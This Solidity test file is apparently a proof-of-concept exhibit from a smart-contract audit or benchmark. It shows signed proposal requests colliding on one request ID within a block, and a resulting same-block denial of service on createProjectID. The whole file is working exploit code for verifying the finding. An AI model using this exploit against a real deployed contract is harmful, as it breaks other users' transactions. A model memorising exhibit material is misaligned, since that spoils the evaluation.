// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L03_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address relayer = address(0xBEEF);

        bytes32 project1 = keccak256("project-1");
        bytes32 project2 = keccak256("project-2");
        string memory recParam = "eyJ0eXBlIjoiREEifQ==";
        string memory url1 = "https://solver-a.example";
        string memory url2 = "https://solver-b.example";

        bytes memory sig1 = _signProposal(pk, project1, recParam, url1);
        bytes memory sig2 = _signProposal(pk, project2, recParam, url2);

        // Relayer submits two distinct signed proposal requests in the same block.
        vm.startPrank(relayer);
        bytes32 request1 =
            blueprint.createProjectIDAndProposalRequestWithSig(project1, recParam, url1, sig1);
        bytes32 request2 =
            blueprint.createProjectIDAndProposalRequestWithSig(project2, recParam, url2, sig2);
        vm.stopPrank();

        // Distinct signed payloads (different projectId + serverURL) collide on requestID.
        assertEq(request1, request2, "distinct signed proposal requests did not collide");
        assertTrue(request1 != bytes32(0), "empty request id");

        (, bytes32 storedProposal1,) = blueprint.getProjectInfo(project1);
        (, bytes32 storedProposal2,) = blueprint.getProjectInfo(project2);
        assertEq(storedProposal1, request1, "project1 proposal id mismatch");
        assertEq(storedProposal2, request1, "project2 proposal id mismatch");

        _impact("broken_invariant", 1);

        // Same-block collision also DoSes a legitimate second createProjectID for the same user.
        address user = address(0xCAFE);
        vm.prank(user);
        bool okBefore =
            _probe("createProjectID", address(blueprint), abi.encodeWithSignature("createProjectID()"));
        assertTrue(okBefore, "first createProjectID failed");

        vm.prank(user);
        bool okAfter =
            _probe("createProjectID", address(blueprint), abi.encodeWithSignature("createProjectID()"));
        assertFalse(okAfter, "second createProjectID in same block succeeded");
    }

    function _signProposal(uint256 pk, bytes32 projectId, string memory recParam, string memory serverURL)
        private
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestProposalDigest(projectId, recParam, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
